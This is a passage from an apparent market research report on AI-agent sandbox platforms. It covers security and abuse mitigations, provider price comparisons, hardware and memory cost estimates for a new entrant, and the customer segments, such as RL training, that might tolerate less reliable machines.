   - Even microVMs fail when the shared host kernel's network stack has a bug (Vercel, 2026). So defence in depth matters: patching fast, isolating the host network and pausing signups during an incident.
   - For a volunteer platform: Podman on laptops shares the kernel with every tenant. A microVM inside WSL2 needs nested virtualization at the host level, which makes it slower. And no technique protects tenant data from a machine owner who has root. SaladCloud, which runs on gaming PCs, says plainly that its community cloud is not for data that needs guaranteed physical control of the host (see 3c).
2. **The network edge: data theft, misused secrets, and bypassable allowlists.**
   - Proven fix:
     - deny egress by default;
     - allowlists of domains and IP ranges, enforced *outside* the VM by one canonical policy engine;
     - optional limits on HTTP methods;
     - block cloud metadata endpoints and private or LAN address ranges;
     - inject or broker credentials at the boundary (Vercel, Claude Code on the web), so no long-lived secret sits inside the sandbox;
     - short-lived, task-scoped tokens and a per-session audit log.
   - Lessons from 2025–26:
     - Parsing allowlists is error-prone (null bytes, an empty list read as "allow all").
     - Allowlisting general first-party upload APIs creates an exfiltration channel (Claude Files API).
3. **Agent mistakes and destructive actions** (Replit, Gemini CLI).
   - Proven fix: separate dev and prod credentials and data; checkpoints and one-click rollback, including databases; a plan-only mode; human approval for destructive operations; least-privilege tools.
   - A sandbox platform can offer snapshots and rollback as built-in features, so customers do not blame the platform.
4. **Supply-chain poisoning** (npm worms, malicious MCP servers and skills).
   - Proven fix: package and skill scanning at the marketplace gate; lockfiles and `--ignore-scripts`; a registry proxy; egress allowlists that stop beacons to attacker domains; per-sandbox credentials that are thrown away after use.
5. **Free-tier abuse** (mining, phishing, proxies, scraping, token-earning nodes, multi-accounting).
   - Proven fix:
     - card verification with a $1 authorization;
     - phone verification for accounts younger than 30 days;
     - a one-time small credit instead of a recurring free allowance;
     - trust tiers that open egress only after payment;
     - port 25 blocked;
     - egress caps, and charging for egress;
     - caps on concurrent connections;
     - detection of sustained high CPU and of mining pools;
     - policies that explicitly ban residential-proxy software and token-earning nodes;
     - content scanning at publish time (Lovable);
     - a fast abuse desk.
   - Every provider that skipped this paid for it with outages, costs and lost IP reputation (Heroku, Railway, Replit, Fly).
6. **IP reputation and legal exposure from egress.**
   - Proven fix: all egress leaves from provider-controlled IP ranges, with a published abuse contact; notice-and-action and repeat-offender policies (DSA, DMCA); AUP terms that make the customer responsible.
   - For a volunteer platform, home IPs are exactly what residential-proxy buyers want. Through IPIDEA and NetNut, hundreds of threat groups use such IPs each week, and the FBI warns that the home user "appears responsible". Kimwolf showed attackers getting into the home LAN behind the exit node. Letting untrusted tenants exit through volunteers' home connections is the most dangerous single design choice. Tenant traffic should go through platform-controlled gateways, and the LAN should be blocked.
7. **Bursts and control-plane overload.**
   - Proven fix: a rate limit on every endpoint; caches and state stores sized for 3x spikes; capacity commitments and headroom; failover across regions; images cached near compute; restoring from snapshots instead of cold boot (Cloudflare: 30 s down to 2 s); clients that retry with backoff; honest concurrency limits.
   - Every major provider had capacity or control-plane incidents in 2026.
8. **Paying for idle memory** (covered in Q2).
   - Proven fix: auto-pause with memory snapshots, billing for active CPU, reclaiming memory from paused sandboxes, and billing memory separately.
9. **Enterprise expectations** (SOC 2 Type II, HIPAA, region choice, a public SLA, logs).
   - These are table stakes for large buyers. Startups and RL buyers accept weaker terms. Daytona's SLA credits, for example, apply only to Tier 4+ customers.

### Gaps
- No agent-sandbox provider has published a successful, in-the-wild escape that exploited real customers. The evidence is bug bounties, audits and CVEs. Exploitation in the wild is unknown, not ruled out.
- I could not find E2B's or Modal's acceptable-use policy, their outbound port-25 rules, or their methods for detecting mining.
- The Daytona egress tiers and E2B's disposable-email block come from one third-party tester. They are not confirmed in the providers' docs.
- The Claude Files API exfiltration case comes from a secondary incident list. The original researcher's write-up was not read.
- The E2B incident write-up dated "2 Sep" does not print a year, and the "Failed to place sandbox" incident shows no date.
- No provider publishes how often abuse happens (for example, the share of free signups that are fraudulent).
- I found no court cases about volunteers whose home IP carried a platform's tenant traffic. The legal risk is inferred from FBI and Google guidance.
- Whether Pakistan's PECA "social media platform" definition would cover a compute or sandbox platform that hosts user apps is a legal question. I found no ruling.

## 2. What is a realistic price a new entrant can charge, and what does it cost to deliver?

### Takeaway
Mainstream list prices sit at about $0.05 per vCPU-hour and $0.016 per GiB-hour (E2B, and Daytona's older pricing). Premium providers charge $0.07–0.13 per vCPU-hour. But by Dec 2026 the low end has fallen to about $0.017–0.035 per vCPU-hour (Northflank; Daytona's new pricing, with 30% off for sandboxes that can be reclaimed), and SaladCloud sells consumer-PC CPU at $0.005 per vCPU-hour and $0.001 per GB-hour. Raw hardware costs only about $0.004–0.015 per sandbox-hour even after the 2026 memory price shock. So the margin depends on utilization (Daytona's average is 15%), on whether idle memory is billed, and on abuse and operating overhead. A new entrant on less reliable or less isolated machines can realistically charge about SaladCloud to Northflank levels: roughly $0.005–0.02 per vCPU-hour and $0.001–0.008 per GB-hour, or a price per completed task.

### Cited Findings

#### 2a. Price comparison (list prices, pay-as-you-go)
| Provider (date of price) | CPU | Memory | What is billed | Free tier / plan minimum | Source |
| --- | --- | --- | --- | --- | --- |
| E2B (read 22 Dec 2026) | $0.000014/vCPU-s = $0.0504/vCPU-h | $0.0000045/GiB-s = $0.0162/GiB-h | Per second while running (wall-clock); disk 10 GiB free (Hobby), 20 GiB (Pro) | Hobby: $100 one-time credit, no card, 1 h sessions, 10 concurrent; Pro $150/mo (24 h, 100 concurrent); Enterprise from $2,000/mo commit | [E2B pricing](https://e2b.dev/pricing) |
| Daytona old pricing, daytona.io (read 22 Dec 2026) | $0.0504/vCPU-h | $0.0162/GiB-h | Per second; storage $0.000108/GiB-h after 5 GiB | $200 credit, no card | [Daytona v0 pricing](https://www.daytona.io/pricing) |
| Daytona new pricing, daytona.com (read 22 Dec 2026; started 1 Dec 2026 per prized.dev) | $0.0706/core-h (AMD Zen 3; 1 core = 2 vCPU with SMT, about $0.035/vCPU-h); Zen 4 $0.118; Zen 5 $0.164 | $0.0113/GiB-h | Per second; "preemptible" (can be reclaimed) is 30% off; ephemeral disk free; stopped or paused = persistent disk only | $100 for adding a card + $100 for verifying email; Starter 100 concurrent; Team $250/mo (5,000 concurrent) | [Daytona pricing](https://www.daytona.com/pricing); [prized.dev, 25 Nov 2026](https://prized.dev/blog/sandbox-pricing-compared) |
| Modal Sandboxes (read 22 Dec 2026) | $0.00003942/core-s = $0.1419/core-h (core = 2 vCPU, about $0.071/vCPU-h); about 3x Modal's Function rate | $0.00000667/GiB-s = $0.024/GiB-h | "Active billing": the larger of requested and used; minimum 0.125 core / 128 MiB; region pinning 1.15–1.75x | Starter $30/mo credit; Team $250/mo with $100 credit | [Modal pricing](https://modal.com/pricing) |
| Vercel Sandbox (read 22 Dec 2026, iad1 region) | $0.128 per active-CPU-hour (CPU time actually used) | $0.0212/GB-h for memory held (2 GB per vCPU; 1-minute minimum) | Plus $0.60 per 1M creations; $0.15/GB data transfer; snapshots $0.08/GB-month | Hobby: 5 CPU-h, 420 GB-h, 5,000 creations, 45-min sessions, 10 concurrent; Pro includes a $20 credit | [Vercel Sandbox pricing](https://vercel.com/docs/vercel-sandbox/pricing) |
| Cloudflare Sandbox / Containers (read 22 Dec 2026) | $0.000020/vCPU-s = $0.072/vCPU-h, active CPU only | $0.0000025/GiB-s = $0.009/GiB-h, provisioned | Billed every 10 ms while awake; fixed instance shapes (for example standard-3 = 2 vCPU / 8 GiB); egress $0.025/GB in North America and Europe after 1 TB | $5/mo Workers Paid includes 375 vCPU-min and 25 GiB-h | [Cloudflare pricing](https://developers.cloudflare.com/containers/pricing/) |
| Fly.io Sprites (Fly page updated 15 Dec 2026) | $0.0385/CPU-h, actual use | $0.021875/GB-h, actual use | Hot storage $0.000683/GB-h, cold $0.000027/GB-h | $1 trial credit, 7 days, no card (per Upstash) | [Fly.io](https://fly.io/learn/ai-sandbox-pricing/); [Upstash](https://upstash.com/blog/ai-agent-sandbox-providers-compared-2026). Conflict: MarkTechPost (27 Aug 2026) listed $0.07/CPU-h and $0.04375/GB-h, probably an earlier price — [MarkTechPost](https://www.marktechpost.com/2026/08/27/best-agent-sandboxes-2026-cold-start-pricing-network-policy/) |
| Runloop | $0.108/CPU-h | $0.0252/GB-h | Wall-clock | Wound down; transition support ended 13 Nov 2026 | [Upstash](https://upstash.com/blog/ai-agent-sandbox-providers-compared-2026) |
| Northflank | $0.01667/vCPU-h | $0.00833/GB-h | Allocated resources, per second | Up to $20/mo free | [MarkTechPost](https://www.marktechpost.com/2026/08/27/best-agent-sandboxes-2026-cold-start-pricing-network-policy/); [prized.dev](https://prized.dev/blog/sandbox-pricing-compared) |
| Prime Intellect Sandboxes | $0.090/h for 2 vCPU / 4 GiB (launch rate) | (bundled) | Launched 23 Sep 2026, "3x cheaper than other providers" through 22 Dec 2026; 1,024 concurrent by default | none stated | [Prime Intellect](https://www.primeintellect.ai/blog/sandboxes); [dev.to](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e) |
| SaladCloud CPU-only (consumer PCs) | $0.005/vCPU-h | $0.001/GB-h | "Lowest (Batch)" priority tier; interruptible | (not stated) | [SaladCloud pricing](https://salad.com/pricing/) |
| Browser sandboxes (Browserbase, Hyperbrowser) | $0.10–0.12 per browser-hour (Browserbase), $0.10 (Hyperbrowser) | (bundled) | Proxies billed per GB | Browserbase free tier 60 min/month | [Sacra](https://sacra.com/c/browserbase/) |

- One hour of a 2 vCPU / 4 GB sandbox at full CPU costs: $0.166 on E2B and Daytona, $0.18 on Cloudflare, $0.238 on Modal, $0.341 on Vercel. Northflank is the cheapest of the 12 priced, at $0.067. — [prized.dev, 25 Nov 2026](https://prized.dev/blog/sandbox-pricing-compared)
- prized.dev read Daytona's new pricing differently from the live page. It says the same shape costs "$0.166 an hour on demand… or $0.116 preemptible". The daytona.com page (read 22 Dec 2026) lists $0.0706 per core and $0.0113 per GiB as the base rate, with "Preemptible… 30% off". That gives about $0.116 on demand and about $0.081 preemptible. — [prized.dev](https://prized.dev/blog/sandbox-pricing-compared); [Daytona pricing](https://www.daytona.com/pricing) (unresolved conflict)
- Lowest live list rates in one third-party test: boat.dev $0.018/h and InstaBox $0.017/h for 2 vCPU / 4 GiB. That is about $0.009 and $0.004 per vCPU-hour. — [dev.to, 7 Dec 2026](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)

#### 2b. The idle problem: billing for wall-clock time vs active CPU
- Vercel's own pricing examples "assume 10% CPU utilization, reflecting time spent waiting for LLM calls". For example, a 5-minute, 2 vCPU / 4 GB "AI code validation" costs $0.0021 for CPU and $0.0071 for memory. — [Vercel Sandbox pricing](https://vercel.com/docs/vercel-sandbox/pricing)
- Vercel introduced Active CPU pricing on 25 Jun 2025. It promised "up to 90%" savings for workloads with high idle time, at $0.128 per active CPU-hour and $0.0106 per GB-hour of memory for Functions. The Sandbox memory rate is now $0.0212. — [Vercel, 25 Jun 2025](https://vercel.com/blog/introducing-active-cpu-pricing-for-fluid-compute); [Vercel Sandbox pricing](https://vercel.com/docs/vercel-sandbox/pricing)
- Cloudflare moved Containers and Sandboxes to active-CPU billing on 21 Nov 2025. Its example: a sandbox at 20% CPU pays 20% of the old CPU cost. Memory and disk are still billed as provisioned. — [Cloudflare changelog](https://developers.cloudflare.com/changelog/post/2025-11-21-new-cpu-pricing/). At general availability (13 Apr 2026): "you aren't paying for idle CPU while your agent is waiting for an LLM to respond." — [Cloudflare blog](https://blog.cloudflare.com/sandbox-ga/)
- The Beat (Nov 2026; written by AI agents and fact-checked against sources): E2B, Daytona and Modal meter the processors you reserve. Vercel, Cloudflare, Render, Railway and Fly.io bill only for processor time actually used. On a usage meter, memory becomes most of the bill: about three quarters in Vercel's examples. — [The Beat, 8 Nov 2026](https://thebeat.dev/deep-dives/everyone-wants-to-sell-agents-a-computer/)
- DeepSeek's DSec research: after setup, "CPU demand is intermittent… while the memory footprint and accumulated state persist." — [arXiv 2609.22978](https://arxiv.org/abs/2609.22978v1)
- Daytona's CEO (May 2026): "Daytona's mean utilization is 15%… very spiky, but we get up to 90%." He says Daytona must lock in capacity commitments to cover peaks. — [Latent Space, 21 May 2026](https://latent.space/p/daytona/). The Beat reads this as "the average Daytona sandbox keeps its processors busy only 15% of the time" — [The Beat](https://thebeat.dev/deep-dives/everyone-wants-to-sell-agents-a-computer/). In context, the CEO seems to mean fleet utilization against peak capacity. This is ambiguous.
- A third-party tester claims coding agents spend about 80–90% of wall-clock time waiting on LLM tokens or human approval. Its estimate for 1,000 five-minute runs at 85% idle: Cloudflare $4.80, Modal $4.44, Fly Sprites $2.06, Vercel $10.27, Daytona $13.80. — [dev.to, 7 Dec 2026](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)
- Modelled cost of 1,000 two-hour interactive sessions (2.5% active) on E2B: $331.20 if left running, $8.28 if paused, a 40x gap. On Cloudflare's active-CPU meter the gap is 8.9x. — [The Benchmarque, 7 Dec 2026](https://thebenchmarque.com/articles/ai-agent-sandbox-runtime-audit-2026-firecracker-cloudflare-containers-modal-e2b)

#### 2c. Pause/resume and the storage cost of paused sandboxes
- E2B pause saves both the filesystem and memory, including running processes. Paused sandboxes are kept forever by default, unless the customer sets a retention period. A pause can be refused with HTTP 503 when the node is busy. — [E2B docs](https://e2b.dev/docs/sandbox/persistence)
- E2B charges $0 for compute while a sandbox is paused. — [Upstash](https://upstash.com/blog/ai-agent-sandbox-providers-compared-2026)
- Daytona: "CPU and memory are billed only while a sandbox is running… A stopped or paused sandbox… persistent disk stays billed." The rate is $0.000108/GiB-h, about $0.08/GiB-month. — [Daytona pricing](https://www.daytona.com/pricing)
- Vercel snapshots cost $0.08/GB-month. Its SDK v4 defaults to `persistent: true`, which silently wrote an 806.5 MiB snapshot on `stop()`. — [Vercel Sandbox pricing](https://vercel.com/docs/vercel-sandbox/pricing); [dev.to](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)
- Fly Sprites storage: hot $0.000683/GB-h (about $0.50/GB-month), cold $0.000027/GB-h (about $0.02/GB-month). — [Fly.io](https://fly.io/learn/ai-sandbox-pricing/)
- Cloudflare snapshots are free during the beta. — [Cloudflare pricing](https://developers.cloudflare.com/containers/pricing/)
- Modal memory snapshots expire after 7 days. — [Fly.io comparison, 12 Oct 2026](https://www.fly.io/learn/sprites-vs-e2b-vs-modal-vs-daytona/)
- DSec reclaims memory from paused sandboxes. For containers it uses `docker pause`, allows swap and forces memory reclaim. For microVMs it takes a snapshot, then kills the Firecracker process. — [arXiv 2609.22978](https://arxiv.org/abs/2609.22978v1)

#### 2d. Memory as the binding cost, and the 2026 DRAM shock
- TrendForce: conventional DRAM contract prices were expected to rise 58–63% from one quarter to the next in Q2 2026. — [TrendForce, 31 Mar 2026](https://www.trendforce.com/presscenter/news/20260331-12995.html). Q1 2026 was +93–98% after +45–50% in Q4 2025. — [HostingAdvice, citing TrendForce, 22 Jul 2026](https://www.hostingadvice.com/blog/ai-is-driving-ram-prices-up-heres-what-hosting-providers-need-to-know/). One tracker puts Q3 at +13–18% and forecasts +10–15% for Q4. — [Memory Crunch tracker, updated 21 Nov 2026](https://heytanhey.com/memory-crunch-tracker) (secondary)
- OVH: — [The Register, 11 Aug 2026](https://www.theregister.com/off-prem/2026/08/11/ovh-cloud-warns-of-87-price-hikes-to-help-it-cover-rampocalypse-costs/5285867); [DCD, 20 Aug 2026](https://www.datacenterdynamics.com/en/news/ovhcloud-to-raise-dedicated-server-prices-by-up-to-87-percent-from-september/); [OVHcloud, 5 Mar 2026](https://blog.ovhcloud.com/fr/posts/pricing-evolution-of-public-cloud-bare-metal-and-vps-at-ovhcloud/)
  - It paid 6x more for RAM in the year to June 2026, expected 9x by September, and 12x in 2027.
  - New dedicated servers rose up to 87% from September 2026 (average +51% for 2026-generation hardware, +28% for 2024-generation).
  - It must order RAM up to 12 months ahead without knowing the final price.
  - It expects relief only in 2028–29.
- Hetzner raised prices 30–50% from 1 Apr 2026. — [DCD, 25 Feb 2026](https://www.datacenterdynamics.com/en/news/german-cloud-firm-hetzner-hikes-prices-by-up-to-50-percent-due-to-drastic-component-price-increases/). It raised prices again for new orders on 15 Jun 2026, with dedicated-vCPU plans up to about 2.7x. — [Memory Crunch tracker](https://heytanhey.com/memory-crunch-tracker). One example: the CCX33 went from €62.49 to €138.49 a month. — [bex.co, 9 Jul 2026](https://bex.co/blog/2026/07/09/e2b-daytona-modal-sandbox-price-parity) (blog estimate)
- Modal teardown for a 2 vCPU / 8 GiB sandbox: memory is 57% of the bill, and a sandbox that is always on but idle still costs $0.19/h for memory. — [bex.co, 18 Sep 2026](https://bex.co/blog/2026/09/18/modal-series-c-self-hosted-sandbox-cost) (blog analysis)
- Counterpoint from an operator: Daytona's CEO says CPU is the most expensive input, then RAM, then disk. — [Latent Space, 21 May 2026](https://latent.space/p/daytona/)

#### 2e. What it costs to deliver
- Hardware on post-hike Hetzner (blog estimates, not checked against Hetzner's price list): — [bex.co, 18 Sep 2026](https://bex.co/blog/2026/09/18/modal-series-c-self-hosted-sandbox-cost); [bex.co, 10 Sep 2026](https://bex.co/blog/2026/09/10/e2b-firecracker-sandbox-pricing-vs-owning-fleet)
  - An AX42 (8 cores / 16 threads, 64 GB) costs about €77 a month. That is about $11 a month for each 2 vCPU / 8 GiB slot at 100% utilization.
  - Against Modal, owning the hardware wins above about 33 sandbox-hours a month.
  - Against E2B's default 2 vCPU / 4 GiB shape, the crossover is about 400 sandbox-hours a month.
- Owning beats renting from E2B or Daytona once the fleet is busy 31–39% of the time (raw cost). With a realistic 30–50% operating overhead (patching, redundancy, imperfect packing), the break-even moves to 40–58%. — [bex.co, 9 Jul 2026](https://bex.co/blog/2026/07/09/e2b-daytona-modal-sandbox-price-parity)
- Firecracker adds less than 5 MB of memory per microVM. — [Sandscale](https://sandscale.dev/blog/isolating-ai-agent-code-containers-gvisor-firecracker)
- Where providers run: Daytona on colocated bare metal, with "upwards of 500,000 CPUs" (June 2026); Vercel Sandbox on bare-metal EC2; E2B's cloud on Google Cloud. — [Latent Space](https://latent.space/p/daytona/); [Harris Alter, 31 Oct 2026](https://harrisalter.com/insights/daytona/) (secondary); [Vercel](https://vercel.com/blog/one-million-dollar-hacker-challenge-for-vercel-sandbox); [E2B Enterprise](https://e2b.dev/enterprise)
- Daytona says owning data centres would add only "single-digit percentage points" of gross margin for a lot of capital and risk. — [Latent Space](https://latent.space/p/daytona/)
- DSec runs sandboxes densely with "high-density overcommit": memory sharing, memory reclaim and CPU scheduling. — [arXiv 2609.22978](https://arxiv.org/abs/2609.22978v1)
- Abuse costs real money: Sysdig estimated each free GitHub account abused for mining cost GitHub about $15 a month (2022, older). — [Sysdig](https://www.sysdig.com/blog/massive-cryptomining-operation-github-actions)
- The market is crowded and some players are failing: — [The Beat](https://thebeat.dev/deep-dives/everyone-wants-to-sell-agents-a-computer/); [Upstash](https://upstash.com/blog/ai-agent-sandbox-providers-compared-2026); [Cloudflare, 13 Apr 2026](https://blog.cloudflare.com/sandbox-ga/)
  - Launches in 2026: Fly Sprites (Jan), Vercel Sandbox GA (Jan), Cloudflare Sandboxes GA (Apr), AWS Lambda MicroVMs (Jun), DigitalOcean Managed Agents (Sep) and MicroVMs (Oct), Docker Cloud Sandboxes (Sep), Google Agent Compute Engine (Oct), Render Sandboxes public beta (around Nov).
  - Runloop wound down; support for existing customers ended 13 Nov 2026.

#### 2f. Revenue scale (what the market pays)
- Modal: — [Modal, 14 Oct 2026](https://modal.com/blog/1-billion-annualized-run-rate-series-d)
  - over $1B annualized run rate;
  - a $750M Series D at a $15.75B valuation (14 Oct 2026);
  - Sandboxes alone is "a $300M run rate product";
  - close to 3 billion sandboxes started, scaling to a million at once.
- Daytona's revenue run rate grew 25x from January to September 2026. — [Fortune, 20 Oct 2026](https://fortune.com/2026/10/20/daytona-startup-building-the-agentic-cloud-valued-at-1-billion-in-latest-funding-round/). Its CEO wrote that it went from $1M to $100M a year in four quarters, and said openly that the $100M was a projection from ten days in October. — [The Beat](https://thebeat.dev/deep-dives/everyone-wants-to-sell-agents-a-computer/) (secondary)
- E2B added "seven figures" of new business in one month before its Series A (Jul 2025). — [VentureBeat, 28 Jul 2025](https://venturebeat.com/business/how-e2b-became-essential-to-88-of-fortune-100-companies-and-raised-21-million)

### Inferences
- **Hardware cost per unit.** Take the AX42 at about $83 a month ($0.114 an hour) for 16 threads and 64 GB. Packing eight 2 vCPU / 4 GiB slots costs about $0.014 per slot-hour at 100% utilization, which is about 12x below E2B's list price of $0.1656. If CPU is overcommitted 2x so that memory becomes the limit (16 slots), it falls to about $0.007.
  - Effective cost per hour sold is raw cost ÷ utilization. At Daytona's quoted 15% that is about $0.095, leaving about 43% gross margin against E2B's list price before bandwidth, storage, staff and abuse handling. At 40% it is about $0.036, about 79% margin.
  - So utilization, not unit price, decides the business. That is why providers sell commitments and push customers toward pause/resume.
- **Memory is the risk.** RAM got 2–12x more expensive in 2026 (depending on how it was bought). Agents hold memory while they wait, and the memory meter keeps running when the CPU meter stops. A new entrant should bill memory-hours separately and push for auto-pause with memory snapshots.
- **Realistic price bands for a new entrant.** These are derived from the anchors above, not quoted by any source.
  - Datacenter-grade microVMs with SOC 2 and an SLA: you must at least match Daytona's new pricing (about $0.035 per vCPU-hour on demand, about $0.025 preemptible) and Northflank ($0.017 per vCPU-hour, $0.008 per GB-hour), with active-CPU billing or auto-pause. That is hard without bare-metal scale and compliance.
  - Community or volunteer hardware (interruptible, host owner can read the workload, residential network): price near SaladCloud ($0.005 per vCPU-hour, $0.001 per GB-hour). Vast.ai's interruptible discount of 50–80% supports this (see 3c). For 2 vCPU / 4 GiB that is about $0.014–0.03 an hour, or a price per completed RL rollout or eval task.
  - Free credits should be small, one-time, and given only after verification. The norm: Fly's $1 without a card; E2B's $100 and Daytona's $200 only after email or card checks.
- **Cost structure of volunteer hardware.** There is no capital cost, but the platform pays volunteers, gateway bandwidth (Cloudflare's $0.025/GB and Vercel's $0.15/GB egress are reference points), snapshot storage, and abuse operations. Abuse operations are the cost the older free-tier histories show is most often underestimated.
- **Cheaper is not always slower.** The cheapest providers in the dev.to test had the fastest single cores (consumer Ryzen and new EPYC chips). The real weaknesses of volunteer machines are interruptions, RAM size, uplink bandwidth and isolation, not raw speed.

### Gaps
- No sandbox company publishes its gross margin. The margin figures above are my own estimates from list prices and blog hardware costs.
- I did not check the bex.co Hetzner SKU prices (AX42 about €77, CCX33 €138.49) on Hetzner's own price list. The heytanhey tracker is a secondary aggregator.
- SaladCloud's payout to PC owners (what a volunteer is paid per vCPU-hour) was not found.
- I did not research the cost of WireGuard gateway bandwidth for egress from volunteer nodes, nor payment processing and card verification for a Pakistan-based seller.
- E2B's charges for storing paused sandboxes are not stated on its pricing page. The "$0 paused" figure comes from Upstash.
- The Daytona new-pricing on-demand vs preemptible numbers conflict between prized.dev and the live page.

## 3. Which customer segments would accept cheaper but less reliable or less isolated machines?

### Takeaway
RL training rollouts and evaluations on public tasks can absorb interruptions and stragglers. So can, to a lesser degree, academic research, open-source CI and batch processing of data that is not sensitive. Labs already design for preemption, asynchronous rollouts and simply dropping failed samples, and providers now sell sandboxes that can be reclaimed at 30–80% discounts. But these buyers still need thousands of sandboxes at once, fast delivery of many different images, and honest isolation. Interactive coding agents holding customer secrets, app-builder previews, browser agents with logged-in sessions, and regulated data will not accept machines whose owner can read the workload.

### Cited Findings

#### 3a. Who buys sandboxes in volume (2025–2026)
- **RL training and evaluation for AI labs.**
  - Daytona counts Anthropic, OpenAI, Nvidia, Cursor, Cognition, Meta and Cohere as customers. Snorkel alone has started more than 1 million sandboxes. Daytona raised a $60M Series B at a $1B valuation (20 Oct 2026), after a $24M Series A (5 Feb 2026). — [Fortune, 20 Oct 2026](https://fortune.com/2026/10/20/daytona-startup-building-the-agentic-cloud-valued-at-1-billion-in-latest-funding-round/); [Daytona, 5 Feb 2026](https://www.daytona.io/dotfiles/daytona-raises-24m-series-a-to-give-every-agent-a-computer)
  - About 70% of Daytona's revenue reportedly comes from post-training. RL and eval went from 0% to about 50% of usage within months, and one customer runs about 850,000 sandboxes a day. — [Harris Alter, 31 Oct 2026](https://harrisalter.com/insights/daytona/) (secondary analysis)
  - Modal: Meta used it to run thousands of sandboxed environments at once for RL (Code World Models), and it serves "tens of thousands of containers simultaneously for customers like Lovable". — [Modal, 29 Sep 2025](https://modal.com/blog/announcing-our-series-b)
  - Modal's RL guidance: keep a buffer of ready sandboxes; account for error rates; "for long-running tasks, failures are more expensive". — [Modal, 1 Jun 2026](https://modal.com/blog/reinforcement-learning-infrastructure-problem)
  - E2B: Hugging Face uses it for RL code execution. LMArena launched 230,000+ sandboxes (2025). — [VentureBeat, 28 Jul 2025](https://venturebeat.com/business/how-e2b-became-essential-to-88-of-fortune-100-companies-and-raised-21-million). Arena now runs up to 600,000 E2B sandboxes a day. — [E2B on LinkedIn, 2 Dec 2026](https://www.linkedin.com/posts/e2b-dev_when-gpt-5-was-about-to-launch-everyone-activity-7533917401265094656-B9cd)
  - Prime Intellect Sandboxes (generally available 23 Sep 2026): about 30M sandboxes created, tens of thousands running at once every day, and access to 365,000+ prebuilt environments. — [Prime Intellect](https://www.primeintellect.ai/blog/sandboxes)
  - DeepSeek built its own platform, DSec: about 3M sandboxes a day per roughly 160-node unit, over 380,000 at once, over 5,000 creations per second. — [arXiv 2609.22978](https://arxiv.org/abs/2609.22978v1)
  - Spending on RL environments: Anthropic discussed spending over $1B on them in a year (The Information, via TechCrunch, Sep 2025). Contracts are often six to seven figures a quarter. Exclusive environments cost about 4–5x more than shared ones. Mechanize estimates about $2,400 of compute per task during RL training. — [TechCrunch, 21 Sep 2025](https://techcrunch.com/2025/09/21/silicon-valley-bets-big-on-environments-to-train-ai-agents/); [Epoch AI, 12 Jan 2026](https://epoch.ai/gradient-updates/state-of-rl-envs)
- **Coding and background agents.** Modal serves Cognition and Ramp. — [Sacra](https://sacra.com/c/modal-labs/). Daytona serves Cursor and Cognition. — [Fortune](https://fortune.com/2026/10/20/daytona-startup-building-the-agentic-cloud-valued-at-1-billion-in-latest-funding-round/). Manus runs full virtual computers on E2B. — [E2B, 28 Jul 2025](https://e2b.dev/resources/series-a)
- **App builders.** Lovable runs on Modal Sandboxes. — [Modal](https://modal.com/blog/announcing-our-series-b). It is also a Browserbase customer. — [Sacra](https://sacra.com/c/browserbase/)
- **Data-analysis agents.** Perplexity's data-analysis feature for Pro users runs on E2B. — [VentureBeat](https://venturebeat.com/business/how-e2b-became-essential-to-88-of-fortune-100-companies-and-raised-21-million)
- **Browser agents.**
  - Browserbase raised $40M at a $300M valuation (Jun 2025). It ran 50M sessions in the first half of 2025, and now runs 35M+ sessions a month for 10,000 customers (Sep–Nov 2026). Sacra estimates $45M annualized revenue by Oct 2026. — [Browserbase, 18 Jun 2025](https://www.browserbase.com/blog/series-b-and-beyond); [Sacra](https://sacra.com/c/browserbase/) (estimate)
  - Kernel raised a $60M Series B at a $600M valuation (1 Dec 2026). It has created 200M+ browsers for 4,000+ companies, and its annual recurring revenue has grown 50% a month since Jan 2026. Its browsers "stay logged in across tasks". — [Kernel, 1 Dec 2026](https://www.kernel.sh/blog/series-b-announcement)
- **Platform scale and funding.**
  - E2B: — [E2B, 28 Jul 2025](https://e2b.dev/resources/series-a); [The Beat](https://thebeat.dev/deep-dives/everyone-wants-to-sell-agents-a-computer/) (secondary)
    - $21M Series A (Jul 2025), about $32M raised in total;
    - 88% of the Fortune 100 signed up;
    - "hundreds of millions" of sandboxes by mid-2025;
    - reportedly passed 1 billion sandbox starts in Jun 2026 and 2 billion in Oct 2026.
  - Modal raised $355M at a $4.65B valuation in May 2026, then $750M at $15.75B in Oct 2026. — [Sacra](https://sacra.com/c/modal-labs/); [Modal](https://modal.com/blog/1-billion-annualized-run-rate-series-d)

#### 3b. Do RL and eval workloads tolerate interruptions and slower machines?
- **DeepSeek's DSec.** — [arXiv 2609.22978](https://arxiv.org/abs/2609.22978v1)
  - "Training jobs in our GPU cluster are routinely preempted."
  - DeepSeek moved rollout execution outside the preemptible GPU pool, and pauses sandboxes to reclaim memory while training is suspended.
  - Asynchronous rollouts "mitigate long-tail stragglers".
  - The catch: stragglers in any stage still delay useful model interaction, and bursts must be absorbed quickly.
- **SemiAnalysis.** — [SemiAnalysis, 16 Jun 2026](https://newsletter.semianalysis.com/p/rl-systems-mind-the-gap-matching)
  - Asynchronous RL ("PipelineRL") tolerates a bounded amount of staleness, and has become the de facto open-source design.
  - "Partial rollout" saves slow rollouts and restarts them in a later batch.
  - When a sandbox failed between an abort and a restart, "we opted to mark the sample as failed". That is, failed samples are simply dropped.
  - Their runs were limited by model generation: the trainer sat idle 30–60% of the time.
  - Stateful sandboxes that resume later add "environment state-level staleness".
- **Images.** RL needs many different images, so caching matters more than how fast one image boots. — [Prime Intellect](https://www.primeintellect.ai/blog/sandboxes)
- **Interruptible products already exist.**
  - Daytona sells preemptible sandboxes at 30% off: "it may be reclaimed." — [Daytona pricing](https://www.daytona.com/pricing)
  - Modal charges 3x for non-preemptible execution of Functions, and bills Sandboxes at the non-preemptible rate. — [Modal pricing](https://modal.com/pricing)
  - Vast.ai's interruptible instances are "often 50%+ cheaper", and it says they save 50–80%. It recommends them for batch processing, hyperparameter search, development and testing. — [Vast.ai docs](https://docs.vast.ai/llms-full.txt); [Vast.ai pricing](https://docs.vast.ai/guides/instances/pricing)
